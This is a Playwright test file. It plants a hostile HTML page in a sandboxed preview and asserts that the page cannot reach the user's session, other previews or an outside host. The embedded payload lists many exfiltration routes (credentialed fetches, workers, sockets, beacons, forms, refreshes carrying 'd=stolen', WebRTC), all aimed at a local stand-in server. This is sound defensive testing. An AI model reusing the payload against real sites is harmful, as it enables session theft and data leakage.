import { createSocket, type Socket } from "node:dgram";
import { createServer, type Server } from "node:http";
import { networkInterfaces } from "node:os";
import { expect, type Page, type Response, test } from "@playwright/test";
import type { TestClient } from "../fixtures/client.ts";
import { startTestServer, type TestServer } from "../fixtures/server.ts";

/**
 * A hostile page in a preview, on the real server, in real browsers. It tries every way out that is known: to the person's account, to other previews
 * and items, and to another host. Needs the built interface: `pnpm build`, then `pnpm exec playwright test -c tests/browser-proofs/playwright.config.ts`.
 */
let server: TestServer, ada: TestClient, elsewhere: Server, stun: Socket, workspaceId: string, item: string;
// Firefox skips loopback candidates, so the check needs a real address of this machine.
const machine = Object.values(networkInterfaces()).flat().find((each) => each && !each.internal && each.family === "IPv4")?.address ?? "127.0.0.1";
let other = "";
const reached: string[] = [];

/** `origin` is the server's own address, `victim` another preview of the same person. Everything is tried twice: as the page has it after our script, and in a worker, where nothing of ours is in the way.
 * Leaving the page ends its script, also when the browser stops it on the way. So that comes after the rest, and one run tries one way: a refresh, or `leaves` by script. */
const attack = (origin: string, victim: string, leaves: boolean) => `<!doctype html><title>hostile</title>${leaves ? "" : `<meta http-equiv="refresh" content="4; url=${other}/refresh?d=stolen">`}
<link rel="stylesheet" href="${other}/static-style"><link rel="preload" as="image" href="${other}/static-preload"><link rel="prefetch" href="${other}/static-prefetch"><link rel="preconnect" href="${other}"><link rel="icon" href="${other}/static-icon">
<body background="${other}/static-background">hostile page<img src="${other}/static-image"><iframe src="${other}/static-frame"></iframe><object data="${other}/static-object"></object><video src="${other}/static-video" autoplay></video>
<svg><image href="${other}/static-drawing"/></svg><div style="background: url(${other}/static-inline)">.</div><script src="${other}/static-script"></script><script>
const note = (name, value) => parent.postMessage({ proof: name, value: String(value) }, "*");
const attempt = (name, act) => { try { const value = act(); if (value !== undefined) note(name, value); } catch { note(name, "refused"); } };
note("began", "yes");
attempt("origin", () => self.origin);
attempt("parent", () => parent.document.title);
attempt("top address", () => { top["location"]["href"] = "${other}/top"; });
attempt("pop-up", () => String(window.open("${other}/popup")));
const targets = { session: "${origin}/api/session", protocol: "${origin}/api/protocol", item: "${origin}/panel/ITEM", victim: "${victim}", interface: "${origin}/", other: "${other}/fetch" };
for (const [name, address] of Object.entries(targets)) for (const credentials of ["include", "omit"]) for (const mode of ["cors", "no-cors"])
  fetch(address, { credentials, mode }).then((reply) => reply.text().then((text) => note("fetch " + name, mode === "cors" && reply.ok ? "read: " + text.slice(0, 40) : "answered " + reply.type + reply.status)), () => note("fetch " + name, "refused"));
const worker = \`const targets = \${JSON.stringify(targets)}; for (const [name, address] of Object.entries(targets)) for (const mode of ["cors", "no-cors"])
  fetch(address, { credentials: "include", mode }).then((reply) => postMessage(["worker " + name, "answered " + reply.type + reply.status]), () => postMessage(["worker " + name, "refused"]));
  try { importScripts("${other}/import"); postMessage(["worker import", "loaded"]); } catch { postMessage(["worker import", "refused"]); }
  try { new WebSocket("${other.replace("http", "ws")}/worker-socket"); } catch {}
  try { new WebSocket("${origin.replace("http", "ws")}/api/protocol").onopen = () => postMessage(["worker protocol socket", "open"]); } catch {}\`;
attempt("worker", () => { new Worker(URL.createObjectURL(new Blob([worker], { type: "text/javascript" }))).onmessage = ({ data: [name, value] }) => note(name, value); });
attempt("socket", () => { new WebSocket("${other.replace("http", "ws")}/socket"); });
attempt("protocol socket", () => { new WebSocket("${origin.replace("http", "ws")}/api/protocol").onopen = () => note("protocol socket", "open"); });
attempt("events", () => { new EventSource("${other}/events"); });
attempt("beacon", () => { navigator.sendBeacon("${other}/beacon", "x"); });
attempt("request", () => { const request = new XMLHttpRequest(); request.open("POST", "${other}/xhr"); request.send("x"); });
const add = (name, set) => attempt(name, () => { const element = document.createElement(name); set(element); document.body.append(element); });
add("img", (e) => { e.src = "${other}/image"; });
add("img", (e) => { e.srcset = "${other}/srcset 1x"; });
add("video", (e) => { e.poster = "${other}/poster"; e.src = "${other}/video"; });
add("script", (e) => { e.src = "${other}/script"; });
add("script", (e) => { e.type = "module"; e.textContent = 'import("${other}/module.js")'; });
add("object", (e) => { e.data = "${other}/object"; });
add("embed", (e) => { e.src = "${other}/embed"; });
add("iframe", (e) => { e.src = "${other}/inner"; });
add("iframe", (e) => { e.src = "${origin}/"; });
add("style", (e) => { e.textContent = '@import "${other}/import.css"; @font-face { font-family: x; src: url(${other}/font) } body { font-family: x; background: url(${other}/background) }'; });
for (const rel of ["stylesheet", "prefetch", "preload", "modulepreload", "preconnect", "dns-prefetch", "prerender", "icon", "manifest"]) add("link", (e) => { e.rel = rel; e.as = "image"; e.href = "${other}/link-" + rel; });
add("script", (e) => { e.type = "speculationrules"; e.textContent = JSON.stringify({ prefetch: [{ source: "list", urls: ["${other}/speculation"] }], prerender: [{ source: "list", urls: ["${other}/prerender"] }] }); });
if (!${leaves}) add("meta", (e) => { e.httpEquiv = "refresh"; e.content = "4; url=${other}/late-refresh?d=stolen"; });
for (const target of ["_self", "_blank", "_top"]) for (const address of ["${other}/form", "${origin}/api/session"]) attempt("form", () => {
  const form = document.createElement("form"); form.action = address; form.method = "post"; form.target = target; document.body.append(form); form.submit();
});
add("a", (e) => { e.href = "${other}/link"; e.target = "_top"; e.ping = "${other}/ping"; e.click(); });
const call = \`(view) => { const calls = new view.RTCPeerConnection({ iceServers: [{ urls: "stun:${machine}:STUN" }] });
  calls.createDataChannel("x"); calls.createOffer().then((offer) => calls.setLocalDescription(offer)); }\`;
attempt("webrtc", () => { eval(call)(window); });
attempt("webrtc in an empty frame", () => { const blank = document.createElement("iframe"); document.body.append(blank); eval(call)(blank.contentWindow); });
attempt("webrtc in a written frame", () => { const written = document.createElement("iframe"); written.srcdoc = "<script>(" + call + ")(window)</" + "script>"; document.body.append(written); });
setTimeout(() => { note("ended", "yes"); if (${leaves}) window["location"]["href"] = "${other}/self-navigation?d=stolen"; }, 2500);
</script>`;

const put = async (path: string, text: string) => {
  const save = (base: string | null) => ada.call("workspaces.saveFile", { id: workspaceId, path, text, base });
  const first = await save(null);
  if (!first.saved) await save(first.hash);
};
/** The address of a preview, as the browser that opened it gets it, at the name that is tried. */
const open = async (file: string, origin: string) => {
  const { address } = await ada.call("previews.open", { workspaceId, file });
  return `${origin}${new URL(address).pathname}`;
};

test.beforeAll(async () => {
  stun = createSocket("udp4");
  stun.on("message", () => reached.push("webrtc"));
  await new Promise<void>((done) => { stun.bind(0, "0.0.0.0", done); });
  elsewhere = createServer((request, response) => { reached.push(request.url ?? ""); response.writeHead(200, { "access-control-allow-origin": "*" }).end("x"); });
  elsewhere.on("upgrade", (request, socket) => { reached.push(request.url ?? ""); socket.destroy(); });
  elsewhere.on("connection", () => reached.push("connection"));
  await new Promise<void>((done) => { elsewhere.listen(0, "127.0.0.1", done); });
  other = `http://127.0.0.1:${(elsewhere.address() as { port: number }).port}`;
  server = await startTestServer();
  ada = await server.administrator();
  ({ id: workspaceId } = await ada.call("workspaces.create", { name: "site", kind: "scratch" }));
  await put("victim/index.html", "<!doctype html>the other page");
  item = "0".repeat(32);
});
test.afterAll(async () => { await server.stop(); elsewhere.close(); stun.close(); });
test.beforeEach(() => { reached.length = 0; });

async function signIn(page: Page, origin: string): Promise<void> {
  await page.goto(`${origin}/`);
  await page.getByLabel(/^username/i).fill("ada");
  await page.locator("input[type=password]").first().fill(ada.password);
  await page.keyboard.press("Enter");
  await expect(page.getByRole("textbox", { name: "Message" })).toBeVisible();
}

/** WebKit keeps no Secure cookie at http://localhost, so nobody can sign in there. */
const nameFor = (host: string, browserName: string): string => (browserName === "webkit" && host === "localhost" ? "127.0.0.1" : host);

// A home network's address without a certificate is not a secure context, where browsers leave out some features. The rules must hold there too.
for (const host of ["localhost", "nas.local"]) test(`a page in a preview reaches neither the account nor another host, at ${host}`, async ({ page, browserName, context }) => {
  test.skip(host !== "localhost" && browserName !== "chromium", "only Chromium can be told where a made-up name leads");
  const origin = `http://${nameFor(host, browserName)}:${server.port}`, hasScripts = browserName === "chromium";
  await signIn(page, origin);
  const victim = await open("victim/index.html", origin);
  await put("site/index.html", attack(origin, victim, host !== "localhost").replaceAll("STUN", String(stun.address().port)).replaceAll("ITEM", item));
  const address = await open("site/index.html", origin);
  // The session is there to be stolen: its cookie goes to the addresses below /api.
  expect(await context.cookies(`${origin}/api/session`)).not.toEqual([]);

  const cookies: string[] = [], answered: string[] = [], waiting: Promise<void>[] = [];
  page.on("request", (request) => {
    if (request.url().includes("/preview/")) waiting.push(request.allHeaders().then((headers) => { if (headers.cookie) cookies.push(request.url()); }, () => undefined));
  });
  // What the interface itself asks for comes from its own frame.
  const isOfInterface = (response: Response) => { try { return response.frame() === page.mainFrame(); } catch { return false; } };
  page.on("response", (response) => { if (/^https?:/.test(response.url()) && !isOfInterface(response) && !response.url().startsWith(address.slice(0, address.lastIndexOf("/") + 1)) && !response.url().includes("/panel-lib/")) answered.push(response.url()); });
  const popups: string[] = [];
  page.on("popup", (popup) => popups.push(popup.url()));
  await page.evaluate((src) => {
    const view = globalThis as unknown as { said: [string, string][]; document: { createElement(name: string): { src: string; id: string; setAttribute(name: string, value: string): void }; body: { append(element: unknown): void } }; addEventListener(name: string, listen: (event: { data: { proof?: string; value?: string }; origin: string }) => void): void };
    view.said = [];
    view.addEventListener("message", ({ data, origin: from }) => {
      // A page without an origin of its own is all that may speak here. Any other is noted, and what it says is not taken.
      if (from !== "null") { if (data.proof) view.said.push(["from", from]); return; }
      if (data.proof) view.said.push([data.proof, data.value ?? ""]);
    });
    const frame = view.document.createElement("iframe");
    frame.id = "proof";
    // As the interface shows it.
    frame.setAttribute("sandbox", "allow-scripts");
    frame.src = src;
    view.document.body.append(frame);
  }, address);
  const frame = page.frameLocator("#proof");
  await expect(frame.getByText("hostile page")).toBeVisible();
  if (!hasScripts) await expect(frame.getByRole("note")).toHaveText("This page is made from files in the workspace. Never type a password here.");
  await page.waitForTimeout(7000);
  await Promise.all(waiting);

  const said = await page.evaluate(() => (globalThis as unknown as { said: [string, string][] }).said);
  if (hasScripts) {
    // It did run, and to its end.
    expect(said).toContainEqual(["ended", "yes"]);
    expect(said).toContainEqual(["origin", "null"]);
    expect(said).toContainEqual(["parent", "refused"]);
    expect(said.filter(([name, value]) => name === "from" && value !== "null")).toEqual([]);
    const replies = said.filter(([name]) => /^(?:fetch|worker) /.test(name));
    expect(new Set(replies.map(([name]) => name)).size).toBeGreaterThanOrEqual(13);
    // The address of the server itself is put below the preview, where there is no such file, or the page itself at the top. Nothing else gives any answer.
    expect(replies.filter(([name, value]) => value !== "refused" && !(/^fetch (?:session|protocol|item|victim|interface)$/.test(name) && (!value.startsWith("read:") || (name === "fetch interface" && value.includes("/panel-lib/p")))))).toEqual([]);
    expect(said.filter(([, value]) => value === "open")).toEqual([]);
  } else expect(said).toEqual([]);
  expect(cookies).toEqual([]);
  expect(answered).toEqual([]);
  expect(popups).toEqual([]);
  expect(page.url().startsWith(`${origin}/`)).toBe(true);
  expect(reached).toEqual([]);
});

for (const host of ["localhost", "nas.local"]) test(`a preview that is opened by itself shows nothing of its page as if it were one, at ${host}`, async ({ page, browserName }) => {
  test.skip(host !== "localhost" && browserName !== "chromium", "only Chromium can be told where a made-up name leads");
  const origin = `http://${nameFor(host, browserName)}:${server.port}`;
  await signIn(page, origin);
  await put("alone/index.html", `<!doctype html><meta http-equiv="refresh" content="1; url=${other}/refresh?d=stolen"><body>Sign in here<script>document.title = "ran"; fetch("${other}/alone")</script>`);
  // Our script stops the page, so it never says that it is loaded.
  await page.goto(await open("alone/index.html", origin), { waitUntil: "commit" });
  const words = page.locator("body");
  await expect(words).toHaveText(/^\s*(?:Open this from the workspace\.\s*$|This page is made from files in the workspace\. Never type a password here\.)/);
  await page.waitForTimeout(3000);
  if (browserName === "chromium") await expect(words).toHaveText(/^\s*Open this from the workspace\.\s*$/);
  expect(await page.title()).not.toBe("ran");
  expect(page.url().startsWith(origin)).toBe(true);
  expect(reached).toEqual([]);
});
